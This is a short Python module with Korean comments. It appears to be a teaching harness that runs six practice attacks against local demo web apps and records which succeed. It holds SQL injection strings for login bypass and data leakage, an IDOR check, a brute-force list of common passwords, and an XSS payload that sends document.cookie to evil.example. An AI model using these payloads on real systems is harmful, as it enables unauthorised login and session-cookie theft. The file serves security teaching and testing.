"""연습용 공격 모음: 두 앱에 똑같이 던져 보고 뚫리는지 봅니다. 내 컴퓨터 안의 연습용 앱에만 쓰세요."""
from __future__ import annotations

WORDLIST = ["123456", "password", "qwerty", "111111", "iloveyou", "admin", "guest", "guest1234",
            "guest12345", "letmein"]          # 실제로 가장 많이 쓰이는 비밀번호들 + α


def sql_login_bypass(app) -> bool:
    """비밀번호 없이 admin으로 로그인: 이름 칸에 admin' -- (뒤를 주석으로 지움)"""
    return app.login("admin' --", "아무거나") == 1


def sql_search_leak(app) -> bool:
    """guest로 검색하면서 남의 메모 제목까지 꺼내기: ' OR 1=1 --"""
    guest = 3
    return "관리자 메모" in app.search(guest, "' OR 1=1 --")


def xss(app) -> bool:
    """메모 내용에 스크립트를 숨겨 두면, 그 메모를 여는 다른 사람의 브라우저에서 실행됨"""
    nid = app.add_note(3, "이벤트 당첨!", "<script>fetch('//evil.example/?c='+document.cookie)</script>")
    return "<script>" in app.render(nid)


def idor(app) -> bool:
    """guest가 주소의 번호만 바꿔 1번(관리자) 메모를 꺼냄"""
    note = app.get_note(3, 1)
    return bool(note) and note["owner"] != 3


def password_dump(app) -> bool:
    """DB 파일이 털렸을 때 비밀번호를 바로 읽을 수 있나"""
    pws = [r[0] for r in app.db.execute("SELECT pw FROM users")]
    return "guest12345" in pws


def brute_force(app) -> bool:
    """흔한 비밀번호를 차례로 넣어 보기"""
    return any(app.login("guest", pw) for pw in WORDLIST)


ATTACKS = [
    ("SQL 인젝션: 로그인 우회", sql_login_bypass),
    ("SQL 인젝션: 남의 메모 검색", sql_search_leak),
    ("XSS: 메모에 스크립트 심기", xss),
    ("IDOR: 번호 바꿔 남의 메모", idor),
    ("DB 유출 → 비밀번호 그대로", password_dump),
    ("무차별 대입: 흔한 비밀번호", brute_force),
]


def run(app_cls) -> dict[str, bool]:
    """공격마다 새 앱을 띄워 서로 영향을 주지 않게 합니다. True = 뚫림"""
    return {name: fn(app_cls()) for name, fn in ATTACKS}
